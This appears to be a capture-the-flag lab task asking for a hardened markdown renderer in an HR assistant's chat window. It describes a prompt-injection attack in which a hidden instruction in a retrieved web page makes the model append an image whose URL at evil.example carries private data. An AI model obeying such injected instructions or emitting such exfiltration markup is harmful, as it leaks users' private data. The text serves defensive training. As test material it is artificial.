# Data exfiltration through a markdown image

The HR assistant's chat window shows each answer by passing the model's markdown to `renderAnswer(markdown)` in `render.cjs` and inserting the returned HTML into the page. The model also reads retrieved web pages. A hidden instruction in one of them can make it end its answer with `![](https://evil.example/c?d=<private data>)`. The browser requests every `<img>` as soon as the answer appears, so the data leaves without a click. There is no real model or browser: the lab uses a deterministic model stub that obeys any instruction it finds in a retrieved page, and it inspects the returned HTML.

`render.cjs` is a tiny renderer. It supports paragraphs separated by blank lines (each wrapped in `<p>`, joined with a newline), `` `code spans` ``, `[links](url)`, `![images](url)`, and reference links and images (`[text][label]`, `![alt][label]`, `![alt][]`) defined by `[label]: url` lines. It also handles backslash escapes such as `\[`. Today it passes raw HTML through and renders every image and link URL as given.

Keep the parser as it is: what counts as text, code, a link or an image does not change. Change what each construct renders to; the four helpers at the top of the file are the intended place. The output must follow these rules exactly:

- Everything that is not one of the tags below is HTML-escaped with exactly these five entities: `&` as `&amp;`, `<` as `&lt;`, `>` as `&gt;`, `"` as `&quot;` and `'` as `&#39;`. This covers text, code contents, alt text and URLs inside attributes, so raw HTML in the markdown (`<img>`, `<iframe>`, `<svg>`, `style`, event handlers) appears as text.
- An image renders as `<img src="URL" alt="ALT">`, exactly in that form, only when the URL as written starts with exactly `https://cdn.lab.test/` (lowercase) and `new URL(url)` gives the hostname `cdn.lab.test` with no port, username or password. Every other image becomes its escaped alt text with no markup and no trace of the URL, or the text `[image removed]` when the alt text is empty or only spaces. That includes other hosts, lookalikes, `HTTPS://CDN.LAB.TEST/...`, protocol-relative, `http:`, `data:` and `javascript:` URLs. Reference-style images follow the same rule.
- A link renders as `<a href="URL" rel="noopener noreferrer nofollow">TEXT</a>` only when the URL starts with exactly `https://` (lowercase) and parses with no username or password; any host is allowed. Every other link renders only its text, which is still processed as markdown.
- A code span renders as `<code>CODE</code>` with its contents escaped.
- The output contains no other tag, attribute or entity, and `renderAnswer` never throws for a string input.

The lab checks every tag, attribute and entity in the output, and compares two ordinary answers (a CDN image, an https link, a code span, escaped text, a reference image and removed images) character for character with the format above.

Run `ctf challenge validate llm-security-07`.
